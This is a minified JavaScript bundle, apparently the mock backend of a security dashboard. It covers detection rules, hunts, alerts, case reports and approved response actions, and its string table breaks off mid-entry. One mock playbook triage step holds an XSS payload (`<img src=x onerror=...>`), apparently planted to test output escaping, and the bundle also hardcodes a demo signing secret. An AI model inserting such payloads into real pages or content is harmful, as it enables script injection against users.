r=e.events.map(e=>Xs(t,n,e)).filter(({otherLogs:e})=>!e),i=r.filter(({matched:e})=>e),a=({parts:e})=>e.flatMap(({items:e})=>e).filter(({matched:e})=>e).length,[o]=r.toSorted((e,t)=>a(t)-a(e)),s=o===void 0?[]:[o];return{hours:168,matched:i.length,times:i.slice(0,5).map(({event:e})=>e.ts),examples:i.length>0?i.slice(0,5):s}}var Qs={en:[`Say in a few words what it detects`,`What it looks for and why it matters`],es:[`Di en pocas palabras qué detecta`,`Qué busca y por qué importa`]};function $s(e,t={product:`linux`,service:`sshd`},n=[[`event.outcome`,`failure`]]){let[r,i]=Qs[e];return[`# ${r}`,`title: `,`id: ${jt()}`,`status: experimental`,`# ${i}`,`description: `,`author: ${P()}`,`date: ${new Date().toISOString().slice(0,10)}`,`logsource:`,...Object.entries(t).map(([e,t])=>`    ${e}: ${String(t)}`),`detection:`,`    selection:`,...n.map(([e,t])=>`        ${e}: '${String(t).replaceAll(`'`,`''`)}'`),`    condition: selection`,`level: medium`,``].join(`
`)}var ec=(e,{id:t,title:n,url:r})=>e.replace(/^title:.*$/m,`title: ${n} (copy)`).replace(/^id:.*$/m,`id: ${jt()}\nrelated:\n    - id: ${t}\n      type: derived`).replace(/^references:$/m,r===null?`references:`:`license: DRL-1.1\nreferences:\n    - ${r}`),tc=(e,t)=>E(409,`Conflict`,`The rule was not changed`,t.map(t=>({path:e,message:t})));function nc(e,t,n,r){let i=Ks(Us(t),e),a=Rs.get(i.id)??[],o=e.rules.find(({id:e})=>e===i.id),s={...i,enabled:o?.enabled??!1};e.rules=[...e.rules.filter(({id:e})=>e!==s.id),s].sort(Fr),e.ruleSources.set(s.id,t);let c=(a[0]?.version??0)+1;return Rs.set(s.id,[{version:c,source:t,writtenBy:n,writtenAt:r},...a]),s}function rc(e,t,{by:n=P(),at:r=new Date().toISOString()}={}){return nc(e,t,n,r)}function ic(t){let n=({id:e,name:n})=>{let r=t();return r.rules.filter(t=>t.origin===`own`&&t.type===`correlation`&&t.id!==e).filter(t=>{let i=r.ruleSources.get(t.id)??``;return i.includes(e)||n!==null&&i.includes(n)}).map(({title:e})=>e)},r=({problems:e})=>e.filter(({severity:e})=>e===`error`).map(({code:e,detail:t})=>({path:`source`,message:`${e} (${t??``})`}));function i(e,n){let r=me.safeParse(e);if(!r.success)return D(r.error);let i=t().rules.find(({id:e})=>e===r.data.id);if(!i)return E(404,`Not Found`,`Rule not found`);let a=zs(i.id);return a===null?tc(`not-own`,[`not one of the dashboard`]):n(i,a)}let a=(e,t)=>R({actor:P(),action:e,target:t.id,details:{title:t.title}});return[y.get(`/api/rules/new`,({request:n})=>{let r=e.safeParse(O(n));if(!r.success)return D(r.error);let{from:i,event:a,language:o}=r.data,s=t();if(i!==void 0){let e=s.rules.find(({id:e})=>e===i),t=s.ruleSources.get(i);return!e||t===void 0?E(404,`Not Found`,`Rule not found`):b.json({source:ec(t,e)})}if(a===void 0)return b.json({source:$s(o)});let c=s.events.find(({id:e})=>e===a);if(!c)return E(404,`Not Found`,`Event not found`);let l=Object.entries(c.fields).filter(([,e])=>e!==null);return b.json({source:$s(o,c.logsources[0],l.slice(0,3))})}),y.post(`/api/rules/check`,async({request:e})=>{let n=De.safeParse(await k(e));return n.success?b.json(Js(t(),n.data.source,n.data.id)):D(n.error)}),y.post(`/api/rules/try`,async({request:e})=>{let n=lt.safeParse(await k(e));if(!n.success)return D(n.error);let i=t(),{source:a,id:o,with:s}=n.data,c=r(Js(i,a,o));if(c.some(({message:e})=>e!==`missing (title)`))return E(400,`Bad Request`,`The rule cannot run`,c);let l=Us(a),u=Ks(l,i);if(s.kind===`recent`)return b.json(Zs(i,l,u));if(s.kind===`line`)return E(400,`Bad Request`,`The line cannot be read`,[{path:`with.text`,message:`the mock does not read lines`}]);let d=i.events.find(e=>e.id===s.id);if(!d)return E(404,`Not Found`,`Event not found`);let f=Xs(l,u,d),p=+!!f.matched;return b.json({hours:null,matched:p,times:[],examples:[f]})}),y.post(`/api/rules`,async({request:e})=>{let n=we.safeParse(await k(e));if(!n.success)return D(n.error);let i=r(Js(t(),n.data.source));if(i.length>0)return E(400,`Bad Request`,`The rule cannot run`,i);let o=rc(t(),n.data.source);return a(`rule.create`,o),b.json(o,{status:201})}),y.put(`/api/rules/:id`,async({params:e,request:n})=>{let o=Te.safeParse(await k(n));if(!o.success)return D(o.error);let{source:s,version:c}=o.data;return i(e,(e,n)=>{if(n.version!==c)return tc(`changed`,[`somebody changed it`]);let i=r(Js(t(),s,e.id));if(i.length>0)return E(400,`Bad Request`,`The rule cannot run`,i);if(s===t().ruleSources.get(e.id))return b.json(e);let o=rc(t(),s);return a(`rule.edit`,o),b.json(o)})}),y.delete(`/api/rules/:id`,({params:e})=>i(e,(e,r)=>{let i=n(e);if(i.length>0)return tc(`breaks`,i);let o=t();o.rules=o.rules.filter(({id:t})=>t!==e.id),o.ruleSources.delete(e.id);let s=new Date().toISOString(),c={version:r.version+1,source:null,writtenBy:P()};return Rs.set(e.id,[{...c,writtenAt:s},...Rs.get(e.id)??[]]),a(`rule.delete`,e),new b(null,{status:204})})),y.get(`/api/rules/:id/versions`,({params:e})=>i(e,e=>b.json({items:Rs.get(e.id)??[]})))]}var ac=new Map;function oc(e,t,n,r){let i=new Map(e.events.map(e=>[e.id,e])),a=e.alerts.filter(e=>e.ruleId===t.id),o=a.flatMap(({id:t})=>e.alertEvents.get(t)??[]).flatMap(e=>i.get(e)??[]).filter(({ts:e})=>e>=n.from&&Date.parse(e)<=r).sort((e,t)=>e.ts<t.ts?1:-1),s=new Map,c=Ot[n.bucket],l=n.utcOffset*6e4;for(let{ts:e}of o){let t=Math.floor((Date.parse(e)+l)/c)*c-l;s.set(t,(s.get(t)??0)+1)}let u=r>=Date.parse(n.to);return{...n,state:u?`done`:`running`,doneTo:new Date(r).toISOString(),events:o.length*3,matches:o.length,alerts:o.length===0?0:a.length,firstMatch:o.at(-1)?.ts??null,lastMatch:o[0]?.ts??null,overTime:[...s].sort(([e],[t])=>e-t).map(([e,t])=>({t:new Date(e).toISOString(),count:t})),found:o.slice(0,50).map(e=>({t:e.ts,silentSince:null,events:1,event:e})),endedAt:u?new Date().toISOString():null}}var sc=({from:e,to:t,utcOffset:n})=>({from:new Date(e).toISOString(),to:new Date(t).toISOString(),state:`running`,doneTo:new Date(e).toISOString(),events:0,matches:0,alerts:0,leftOut:0,firstMatch:null,lastMatch:null,bucket:Date.parse(t)-Date.parse(e)>3*Ot[`1d`]?`1d`:`1h`,utcOffset:n,overTime:[],found:[],startedBy:P(),startedAt:new Date().toISOString(),endedAt:null});function cc(e){function t(t){let n=me.safeParse(t);return n.success?e().rules.find(({id:e})=>e===n.data.id)??E(404,`Not Found`,`Rule not found`):D(n.error)}let n=e=>({hunt:ac.get(e.id)??null}),r=(e,{id:t,title:n})=>R({actor:P(),action:e,target:t,details:{title:n}});return[y.get(`/api/rules/:id/hunt`,({params:r})=>{let i=t(r);if(i instanceof b)return i;let a=ac.get(i.id);if(a?.state===`running`){let[t,n,r]=[a.from,a.to,a.doneTo].map(e=>Date.parse(e)),o=Math.min(n??0,(r??0)+((n??0)-(t??0))/4);ac.set(i.id,oc(e(),i,a,o))}return b.json(n(i))}),y.post(`/api/rules/:id/hunt`,async({params:e,request:i})=>{let a=t(e);if(a instanceof b)return a;let o=ze.safeParse(await k(i));return o.success?a.supported?[...ac.values()].some(({state:e})=>e===`running`)?E(409,`Conflict`,`Another hunt is running`):(ac.set(a.id,sc(o.data)),r(`hunt.start`,a),b.json(n(a),{status:201})):E(409,`Conflict`,`The engine cannot run this rule`):D(o.error)}),y.post(`/api/rules/:id/hunt/stop`,({params:e})=>{let i=t(e);if(i instanceof b)return i;let a=ac.get(i.id);return a?.state===`running`&&(ac.set(i.id,{...a,state:`stopped`,endedAt:new Date().toISOString()}),r(`hunt.stop`,i)),b.json(n(i))})]}async function lc(e,t){let n=new URL(`/api/rules/${e}/playbook?lang=${t}`,window.location.origin),r=await window.fetch(n);return r.ok?se.parse(await r.json()).playbook:null}var uc=864e5;async function dc(e,t){let n=await lc(e,t);return n&&{text:n.summary,byAi:!0}}var fc=e=>{let t=new Map;for(let n of e)t.set(n.ruleId,[...t.get(n.ruleId)??[],n]);return[...t.values()].toSorted((e,t)=>pc(t)-pc(e)||t.length-e.length)},pc=e=>Math.max(...e.map(({level:e})=>At(e))),mc=e=>xe[pc(e)-1]??`informational`;function hc(e,t){let n=new Set(t.flatMap(({id:t})=>e.alertEvents.get(t)??[]));return e.events.filter(({id:e})=>n.has(e)).toSorted((e,t)=>Date.parse(e.ts)-Date.parse(t.ts))}var gc=e=>e.map(e=>`${JSON.stringify({...e,streamId:null})}\n`).join(``);async function _c(e){let t=new TextEncoder().encode(gc(e)),n=[...new Uint8Array(await crypto.subtle.digest(`SHA-256`,t))].map(e=>e.toString(16).padStart(2,`0`)).join(``);return{events:e.length,bytes:t.length,sha256:n,missing:0}}async function vc(e,t,n){let r=Da(e,t);if(r===void 0)return;let{alerts:i,entries:a}=r,o=fc(i),s=await Promise.all(o.slice(0,20).map(async t=>{let[r]=t;if(r===void 0)return[];let i=hc(e,t);return[{ruleId:r.ruleId,title:r.ruleTitle,level:mc(t),alerts:t.length,matches:t.reduce((e,{count:t})=>e+t,0),kept:i.length,firstSeen:t.map(({firstSeen:e})=>e).toSorted()[0]??r.firstSeen,lastSeen:t.map(({lastSeen:e})=>e).toSorted().at(-1)??r.lastSeen,hosts:[...new Set(t.flatMap(({host:e})=>e??[]))],techniques:[...new Set(t.flatMap(({techniques:e})=>e))],tactics:[...new Set(t.flatMap(({tactics:e})=>e))],author:r.author,url:r.ruleUrl,license:r.license,explained:await dc(r.ruleId,n),events:i.filter((e,t)=>t<2||t===i.length-1)}]})),c=new Map;for(let t of i)for(let n of qi(e,t).about){let e=`${n.kind} ${n.name}`;c.set(e,{...n,alerts:(c.get(e)?.alerts??0)+1})}let l=e=>[...c.values()].filter(t=>t.kind===e);return{at:new Date().toISOString(),case:r.case,alerts:i,entries:a,detections:s.flat(),moreRules:Math.max(o.length-20,0),involved:{items:Ue.flatMap(e=>l(e).toSorted((e,t)=>t.alerts-e.alerts).slice(0,12).map(({name:t,importance:n,owner:r,address:i,alerts:a})=>({kind:e,name:t,importance:n,owner:r,address:i,alerts:a}))),more:{host:0,user:0,address:0},countries:i.map(t=>qi(e,t).countries).find(Boolean)??null,threats:Ni(l(`address`).map(({name:e})=>e))},evidence:await _c(hc(e,i))}}var yc=()=>({informational:0,low:0,medium:0,high:0,critical:0}),bc=e=>{let t=yc();for(let{level:n}of e)t[n]+=1;return t},xc=e=>Math.round(Date.parse(`${e}T00:00:00Z`)/uc/7);function Sc(e,t){let n=xc(t);return e.alerts.flatMap((e,t)=>(t*7+n*3)%5<2?[]:[{alert:e,day:(t*5+n)%7}])}async function Cc(e,t,n,r){let i=Date.now(),a=Date.parse(`${t}T00:00:00Z`)+new Date().getTimezoneOffset()*6e4,o=a+7*uc,s=Sc(e,t).filter(({day:e})=>a+e*uc<=i),c=s.map(({alert:e})=>e),l=i>=o,u=e=>!l||e%9==4,d=e=>[`false_positive`,`benign`,`true_positive`][e%3],f=e=>c.filter((t,n)=>!u(n)&&d(n)===e).length,p=fc(c),m=Ea(e).toSorted((e,t)=>e.level===t.level?t.number-e.number:0),h=Wo().filter(({status:e})=>e===`silent`),g=Ea(e).filter(({state:e})=>e===`open`),ee=ks().filter(({state:e})=>e===`active`);return{at:new Date(i).toISOString(),week:t,timeZone:n,from:new Date(a).toISOString(),to:new Date(o).toISOString(),alerts:{byLevel:bc(c),before:bc(Sc(e,Ye(t,-7)).map(({alert:e})=>e)),byDay:[0,1,2,3,4,5,6].map(e=>({day:Ye(t,e),byLevel:bc(s.filter(t=>t.day===e).map(({alert:e})=>e))})),outcome:{open:c.filter((e,t)=>u(t)).length,openSevere:c.filter(({level:e},t)=>u(t)&&At(e)>=4).length,truePositive:f(`true_positive`),falsePositive:f(`false_positive`),benign:f(`benign`)}},cases:{opened:m.length,closed:m.length-g.length,toOpen:1560,toClose:m.length>g.length?6540:null,items:m,total:m.length},rules:await Promise.all(p.slice(0,5).flatMap(e=>{let[t]=e;if(t===void 0)return[];let{ruleId:n,ruleTitle:i,author:a,ruleUrl:o,license:s}=t;return dc(n,r).then(t=>({ruleId:n,title:i,level:mc(e),alerts:e.length,hosts:new Set(e.flatMap(({host:e})=>e??[])).size,falsePositives:Math.floor(e.length/3),author:a,url:o,license:s,explained:t}))})),moreRules:Math.max(p.length-5,0),watched:{hosts:Wo().filter(({lastSeenAt:e})=>e!==null).length,events:e.events.length*7},exceptions:{items:ee.slice(0,1).map(({id:e,ruleTitle:t,reason:n,createdBy:r,until:i})=>({id:e,rule:t,reason:n,createdBy:r,until:i})),added:Math.min(ee.length,1),inForce:ee.length},pending:i-o>=7*uc?null:{unseen:bc(e.alerts.filter(({status:e})=>e===`new`)),openCases:g.length,casesWithoutOwner:g.filter(({owner:e})=>e===null).length,silentHosts:{items:h.map(({name:e,lastSeenAt:t})=>({name:e,lastSeenAt:t})),total:h.length}}}}var wc=()=>E(401,`Unauthorized`,`Sign in to continue`);function Tc(e){return[y.get(`/api/cases/:id/report`,async({params:t,request:n})=>{if(!N())return wc();let r=v.safeParse(t);if(!r.success)return D(r.error);let i=nt.safeParse(O(n));if(!i.success)return D(i.error);let a=await vc(e(),r.data.id,i.data.lang);return a?b.json(a):E(404,`Not Found`,`Case not found`)}),y.get(`/api/cases/:id/evidence`,async({params:t})=>{if(!N())return wc();let n=v.safeParse(t);if(!n.success)return D(n.error);let r=e(),i=Da(r,n.data.id);if(i===void 0)return E(404,`Not Found`,`Case not found`);let a=hc(r,i.alerts),{number:o,id:s}=i.case,c={number:o,...await _c(a)};return R({actor:P(),action:`case.evidence`,target:s,details:c}),new b(gc(a),{headers:{"Content-Type":`application/x-ndjson; charset=utf-8`,"Content-Disposition":`attachment; filename="${Ie(o)}"`}})}),y.get(`/api/reports/week`,async({request:t})=>{if(!N())return wc();let n=Qe.safeParse(O(t));if(!n.success)return D(n.error);let{week:r,timeZone:i,lang:a}=n.data;return b.json(await Cc(e(),r,i,a))})]}var Ec=`whsec_QSBrZXkgdGhhdCBvbmx5IHRoZSBkZW1vIGhhcywgMzI=`,Dc=36e5,Oc,kc=null,$=()=>Oc??=na();function Ac(e){Oc=[...$().filter(({id:t})=>t!==e.id),e].toSorted((e,t)=>e.name.localeCompare(t.name))}var jc=()=>E(401,`Unauthorized`,`Sign in to continue`),Mc=e=>E(409,`Conflict`,`The action cannot be so`,[{path:e,message:e}]),Nc=(e,t)=>$().some(n=>n.id!==t&&n.name.toLowerCase()===e.toLowerCase()),Pc=(e,t,n)=>R({actor:P(),action:e,target:t,details:n});function Fc(e){if(!N())return jc();let t=v.safeParse(e);return t.success?$().find(({id:e})=>e===t.data.id)??E(404,`Not Found`,`Action not found`):D(t.error)}async function Ic(e,{id:t,tasks:n},r){let i=[...new Map(Da(e,t)?.alerts.map(e=>[e.ruleId,e])).values()].toSorted((e,t)=>xe.indexOf(t.level)-xe.indexOf(e.level));return(await Promise.all(i.map(async({ruleId:e,ruleTitle:t,level:i})=>{let a=await lc(e,r);if(a===null)return[];let o=(t,r)=>r.map((r,i)=>({part:t,index:i,text:r,added:n.some(({guide:n,index:r})=>n?.ruleId===e&&n.part===t&&r===i)}));return[{ruleId:e,title:t,level:i,steps:[...o(`triage`,a.triageSteps),...o(`response`,a.responseSteps)]}]}))).flat()}var Lc=(e,t,n)=>({id:ca(),text:e,state:`open`,guide:t,index:n,addedAt:new Date().toISOString(),addedBy:P(),endedAt:null,endedBy:null,note:null});function Rc(e,t){if(t.length===0)return;e.tasks.push(...t);let n=t.slice(0,20).map(({text:e})=>e);U(e,{kind:`tasks`,count:t.length,first:n})}function zc(e,t){let n=yt.safeParse(t),r=e.runs.find(({id:e})=>e===n.data?.runId);return r===void 0?E(404,`Not Found`,`Run not found`):r.state===`waiting`?r:G(`not-waiting`)}function Bc(e){let t=Ma(e);return[y.get(`/api/cases/:id/guides`,async({params:t,request:n})=>{if(!N())return jc();let r=v.safeParse(t);if(!r.success)return D(r.error);let i=nt.safeParse(O(n));if(!i.success)return D(i.error);let a=Ta(e(),r.data.id);if(a===void 0)return E(404,`Not Found`,`Case not found`);let o=await Ic(e(),a,i.data.lang);return b.json({items:o})}),y.post(`/api/cases/:id/tasks`,({params:e,request:n})=>t(e,n,{schema:at,action:`case.task`,needs:`open`},async(e,t,n)=>{if(`text`in t){Rc(e,[Lc(t.text,null,null)]);return}let r=await Ic(n,e,t.lang),i=[];for(let{ruleId:e,part:n,index:a}of t.steps){let t=r.find(t=>t.ruleId===e),o=t?.steps.find(e=>e.part===n&&e.index===a);if(t===void 0||o===void 0)return E(400,`Bad Request`,`Invalid body`,[{path:`steps`,message:`no guide of this case has this step`}]);let{title:s}=t;o.added||i.push(Lc(o.text,{ruleId:e,title:s,part:n},a))}Rc(e,i)})),y.patch(`/api/cases/:id/tasks/:taskId`,({params:e,request:n})=>t(e,n,{schema:et,action:`case.task`,needs:`open`},(t,{state:n,note:r})=>{let i=ut.safeParse(e),a=t.tasks.find(({id:e})=>e===i.data?.taskId);if(a===void 0)return E(404,`Not Found`,`Task not found`);(a.state!==n||a.note!==r)&&(a.state=n,a.note=r,a.endedAt=n===`open`?null:new Date().toISOString(),a.endedBy=n===`open`?null:P(),U(t,{kind:`task`,text:a.text,state:n,note:r}))})),y.post(`/api/cases/:id/runs`,({params:e,request:n})=>t(e,n,{schema:ye,action:`action.ask`,needs:`open`},(e,{actionId:t,target:n,reason:i})=>{let a=$().find(({id:e,enabled:n})=>e===t&&n);if(a===void 0)return G(`action-off`);let o={kind:a.target,name:n};if(!r(a.target,n))return E(400,`Bad Request`,`Invalid body`,[{path:`target`,message:`must be an IP address`}]);if(e.runs.some(e=>e.state===`waiting`&&e.action.id===t&&e.target.name===n))return G(`asked-already`);let{id:s,name:c,description:l,host:u,approvers:d}=a,f=Date.now(),p=ca();e.runs.unshift({id:p,action:{id:s,name:c,description:l,host:u,approvers:d},target:o,reason:i,state:`waiting`,askedAt:new Date(f).toISOString(),askedBy:P(),expiresAt:new Date(f+24*Dc).toISOString(),decidedAt:null,decidedBy:null,note:null,endedAt:null,error:null}),U(e,{kind:`asked`,run:p,action:c,target:o,reason:i})})),y.post(`/api/cases/:id/runs/:runId/approve`,({params:e,request:n})=>t(e,n,{schema:te,action:`action.approve`,needs:`open`},t=>{let n=zc(t,e);if(n instanceof Response)return n;let r=$().find(({id:e})=>e===n.action.id);if(r===void 0||!r.enabled)return G(`action-off`);if(Date.parse(r.updatedAt)>Date.parse(n.askedAt))return G(`action-changed`);if(n.action.approvers===`other`&&n.askedBy===P())return G(`own-request`);n.state=`sending`,n.decidedAt=new Date().toISOString(),n.decidedBy=P();let{id:i,target:a}=n;U(t,{kind:`approved`,run:i,action:n.action.name,target:a}),r.lastRun={at:n.decidedAt,state:`done`}})),y.post(`/api/cases/:id/runs/:runId/reject`,({params:e,request:n})=>t(e,n,{schema:te,action:`action.reject`,needs:`open`},(t,{note:n})=>{let r=zc(t,e);if(r instanceof Response)return r;Ca(t,r,n)})),y.get(`/api/actions`,()=>N()?b.json({items:$()}):jc()),y.post(`/api/actions`,async({request:e})=>{if(!N())return jc();let t=p.safeParse(await k(e));if(!t.success)return D(t.error);let{credentials:n,...r}=t.data;if($().length>=30)return Mc(`too-many`);if(Nc(r.name))return Mc(`name-taken`);let i=new Date().toISOString(),a={...r,id:ca(),enabled:!0,host:new URL(n.url).host,lastRun:null,createdAt:i,updatedAt:i};return Ac(a),Pc(`action.create`,a.id,{name:a.name}),b.json({action:a,signingSecret:Ec},{status:201})}),y.patch(`/api/actions/:id`,async({params:e,request:t})=>{let n=Fc(e);if(n instanceof Response)return n;let r=pe.safeParse(await k(t));if(!r.success)return D(r.error);let{credentials:i,...a}=r.data;if(a.name!==void 0&&Nc(a.name,n.id))return Mc(`name-taken`);let o={id:n.id,name:a.name??n.name,description:a.description??n.description,target:a.target??n.target,approvers:a.approvers??n.approvers,enabled:a.enabled??n.enabled,host:i===void 0?n.host:new URL(i.url).host,lastRun:n.lastRun,createdAt:n.createdAt,updatedAt:new Date().toISOString()};return Ac(o),Pc(`action.update`,o.id,{name:o.name}),b.json({action:o,signingSecret:null})}),y.delete(`/api/actions/:id`,({params:e})=>{let t=Fc(e);return t instanceof Response?t:(Oc=$().filter(({id:e})=>e!==t.id),Pc(`action.delete`,t.id,{name:t.name}),new b(null,{status:204}))}),y.post(`/api/actions/:id/test`,({params:e})=>{let t=Fc(e);return t instanceof Response?t:(Pc(`action.test`,t.id,{name:t.name}),b.json({ok:kc===null,error:kc}))})]}var Vc=`<img src=x onerror="alert(1)"> Check the parent process.`,Hc={en:{summary:e=>`The rule "${e}" matched. Confirm whether the activity was expected.`,detects:e=>e,matters:`Unexpected activity of this kind often precedes privilege escalation or persistence.`,triage:[`Review the full event and the fields the rule uses.`,Vc,`Look for related alerts on the same host within 15 minutes.`],response:[`Confirm with the system owner.`,`Contain the host if the activity is not explained.`],severity:e=>`Level ${e} reflects how specific the rule is.`,noFalsePositives:`Administrative activity.`},es:{summary:e=>`La regla "${e}" coincidió. Confirma si la actividad era esperada.`,detects:()=>`Eventos que coinciden con las condiciones de la regla.`,matters:`Una actividad inesperada de este tipo suele preceder a una escalada de privilegios o a persistencia.`,triage:[`Revisa el evento completo y los campos que usa la regla.`,Vc,`Busca alertas relacionadas en el mismo host en 15 minutos.`],response:[`Confirma con el responsable del sistema.`,`Contén el equipo si la actividad no tiene explicación.`],severity:e=>`El nivel ${e} refleja lo específica que es la regla.`,noFalsePositives:`Actividad administrativa.`}};function Uc(e,t){if(e.origin!==`sigmahq`||e.path===`rules/sigma/linux/builtin/lnx_buffer_overflows.yml`)return null;let n=Hc[t];return{ruleId:e.id,lang:t,playbook:{summary:n.summary(e.title),whatItDetects:n.detects(e.description??e.title),whyItMatters:n.matters,triageSteps:[...n.triage],falsePositives:e.falsepositives.length>0?e.falsepositives:[n.noFalsePositives],responseSteps:[...n.response],severityRationale:n.severity(e.level)},rule:{title:e.title,author:e.author,url:e.url,license:e.license},generated:{tool:`content-pack/1`,model:`a-model`,at:`2026-10-26T02:47:30+00:00`,review:`unreviewed`,notice:`AI-generated content. Review it before relying on it.`},ruleChanged:null}}function Wc(e,t){let n=performance.now(),r=t.split(`
`),i=e===`linux_auth`?e=>/^\S+\s+\S+\s+\S+[^:]*:/.test(e):e===`sysmon`||e===`windows_event`||e===`journald`||e===`m365_audit`?e=>e.trimStart().startsWith(`{`):e===`syslog`||e===`fortigate`?e=>/^\s*[<{]/.test(e):e===`sysmon_linux`?e=>e.includes(`<Event>`):e=>/^\S+ \S+ \S+ \[[^\]]+\] "/.test(e),a=0,o=0,s=[];return r.forEach((t,n)=>{let r=t.replace(/\r$/,``);r.trim()!==``&&(i(r)?a+=1:(o+=1,s.length<20&&s.push({line:n+1,reason:e===`linux_auth`?`not a syslog line`:`not an access log line`})))}),{accepted:a,rejected:o,rejections:s,alertsCreated:0,alertsUpdated:0,durationMs:Math.round((performance.now()-n)*100)/100,pending:0,late:0}}function Gc(e){return[ti,...li(),...Na(e),...Tc(e),...Bc(e),...Jo(),...Ss(e),...$i(e),...Fi(),...ic(e),...cc(e),...Ls(e),..._i(),...Ga(),...fs(),y.get(`/api/health`,()=>b.json({status:`ok`,db:`ok`,version:`0.1.0-mock`})),...zo(e),y.get(`/api/alerts`,({request:t})=>{let n=de.safeParse(O(t));return n.success?b.json(Do(e(),n.data)):D(n.error)}),y.post(`/api/alerts/bulk`,async({request:t})=>{let n=d.safeParse(await k(t));if(!n.success)return D(n.error);let r=new Date().toISOString(),i=0;for(let t of e().alerts)n.data.ids.includes(t.id)&&(t.status=n.data.status,t.resolution=n.data.resolution??null,t.updatedAt=r,i+=1);return b.json({updated:i})}),y.get(`/api/alerts/:id`,({params:t})=>{let n=v.safeParse(t);if(!n.success)return D(n.error);let r=Oo(e(),n.data.id);return r?b.json(r):E(404,`Not Found`,`No such alert.`)}),y.patch(`/api/alerts/:id`,async({params:t,request:n})=>{let r=v.safeParse(t);if(!r.success)return D(r.error);let i=c.safeParse(await k(n));if(!i.success)return D(i.error);let a=e().alerts.find(e=>e.id===r.data.id);return a?(a.status=i.data.status,a.resolution=i.data.resolution??null,i.data.note!==void 0&&(a.note=i.data.note),a.updatedAt=new Date().toISOString(),b.json(a)):E(404,`Not Found`,`No such alert.`)}),y.get(`/api/rules`,({request:t})=>{let n=i.safeParse(O(t));return n.success?b.json(ko(e(),n.data)):D(n.error)}),y.get(`/api/rules/:id`,({params:t})=>{let n=me.safeParse(t);if(!n.success)return D(n.error);let r=e(),i=r.rules.find(e=>e.id===n.data.id);return i?b.json({rule:i,source:r.ruleSources.get(i.id)??``,waiting:yi(i),own:zs(i.id)}):E(404,`Not Found`,`No such rule.`)}),y.get(`/api/rules/:id/playbook`,({params:t,request:n})=>{let r=me.safeParse(t);if(!r.success)return D(r.error);let i=ee.safeParse(O(n));if(!i.success)return D(i.error);let a=e().rules.find(e=>e.id===r.data.id);if(!a)return E(404,`Not Found`,`Rule not found`);let o=Uc(a,i.data.lang);return o?b.json(o):E(404,`Not Found`,`No playbook for this rule`)}),y.patch(`/api/rules/:id`,async({params:t,request:n})=>{let r=me.safeParse(t);if(!r.success)return D(r.error);let i=bt.safeParse(await k(n));if(!i.success)return D(i.error);let a=e().rules.find(e=>e.id===r.data.id);if(!a)return E(404,`Not Found`,`No such rule.`);let{enabled:o,level:s}=i.data;if(o!==void 0&&(a.enabled=o),s!==void 0){let e=a.authorLevel??a.level;a.level=s??e,a.level===e?delete a.authorLevel:a.authorLevel=e}return b.json(a)}),y.get(`/api/stats/overview`,({request:t})=>{let n=Se.safeParse(O(t));return n.success?b.json(Mo(e(),n.data)):D(n.error)}),y.get(`/api/attack`,({request:t})=>{let n=Je.safeParse(O(t));return n.success?b.json(No(e(),n.data)):D(n.error)}),y.get(`/api/coverage`,()=>b.json(Si)),y.post(`/api/ingest/upload`,async({request:e})=>{let t=re.safeParse(O(e));if(!t.success)return D(t.error);if(!(e.headers.get(`content-type`)??``).startsWith(`text/plain`))return E(415,`Unsupported Media Type`,`Send text/plain.`);let n=await e.text();return new TextEncoder().encode(n).length>5242880?E(413,`Payload Too Large`,`The upload limit is 5 MB.`):b.json(Wc(t.data.source,n))})]}var Kc;function qc(){return Kc??=Mr(),Kc}function Jc(e){Kc=e}var Yc=Gc(qc);function Xc(e,{intervalMs:t=45e3,seed:n=7}={}){let r=tr(n);return n=>{let i=setTimeout(()=>n.onOpen(),0),a=setInterval(()=>{let t=e(),i=S(r,t.alerts.filter(e=>e.level!==`informational`)),a=Date.now(),o=new Date(a).toISOString(),s={...i,id:rr(a,r),status:`new`,resolution:null,note:null,count:1,firstSeen:o,lastSeen:o,createdAt:o,updatedAt:o};t.alerts.unshift(s),t.alertEvents.set(s.id,t.alertEvents.get(i.id)??[]),n.onMessage(`alert.created`,JSON.stringify(s))},t);return{close:()=>{clearTimeout(i),clearInterval(a)}}}}var Zc=[[`Something is trying every page of web-02`,`Algo está probando todas las páginas de web-02`],[`It is our own scanner, which runs once a month. Next time there will be an exception for its address.`,`Es nuestro propio escáner, que corre una vez al mes. La próxima vez habrá una excepción para su dirección.`],[`Somebody got into bastion-01 as deploy`,`Alguien entró a bastion-01 como deploy`],[`I called whoever uses deploy: it was not them.
The account is closed, its keys are changed, and the disk of the machine is being copied.`,`Llamé a quien usa deploy: no fue él.
La cuenta está cerrada, sus claves están cambiadas y se está copiando el disco del equipo.`],[`The same address is on web-01 now. I am looking at what it left there.`,`La misma dirección está ahora en web-01. Estoy viendo qué dejó ahí.`],[`Change the keys of deploy on every server that has them`,`Cambiar las claves de deploy en todos los servidores que las tienen`],[`It had one on six servers. All of them are new.`,`Tenía una en seis servidores. Todas son nuevas.`],[`Look for the same address in the other servers, a week back`,`Buscar la misma dirección en los otros servidores, una semana atrás`],[`It guessed the password of deploy, and hours later it came back through the web.`,`Adivinó la contraseña de deploy, y horas después volvió por la web.`],[`Block an address`,`Bloquear una dirección`],[`The firewall drops what comes from it for a day, and then lets it in again.`,`El firewall descarta lo que viene de ella por un día, y después la deja entrar otra vez.`],[`Disable a user`,`Cerrar la cuenta de un usuario`],[`Closes the account in the directory and ends its sessions. Undo it there.`,`Cierra la cuenta en el directorio y termina sus sesiones. Se deshace ahí.`],[`Security channel`,`Canal de seguridad`],[`On call`,`De guardia`],[`IT manager`,`Jefa de sistemas`],[`Asked the intern team lead to confirm.`,`Le pedí a quien está a cargo de los practicantes que lo confirme.`],[`Password typo during maintenance.`,`Contraseña mal escrita durante el mantenimiento.`],[`Internal QA test of the search template.`,`Prueba interna de calidad de la plantilla de búsqueda.`],[`Blocked 192.0.2.66 at the firewall.`,`Se bloqueó 192.0.2.66 en el firewall.`],[`Quarterly internal vulnerability scan.`,`Escaneo interno de vulnerabilidades de cada trimestre.`],[`Vulnerability scanner of the office: it runs every Monday.`,`Escáner de vulnerabilidades de la oficina: corre cada lunes.`],[`Practice of systems administration, until the term ends.`,`Prácticas de administración de sistemas, hasta que acabe el ciclo.`],[`The databases are being moved.`,`Mudanza de las bases de datos.`],[`Customers and sales`,`Clientes y ventas`],[`Systems`,`Sistemas`],[`Standby database`,`Base de datos de respaldo`],[`Comes and goes`,`Va y viene`],[`Bots that try passwords`,`Bots que prueban contraseñas`],[`Scanner`,`Escáner`],[`List of last year`,`Lista del año pasado`],[`From a forum`,`De un foro`],[`Failed sign-ins`,`Inicios de sesión fallidos`],[`Web errors without the health check`,`Errores web sin la comprobación de 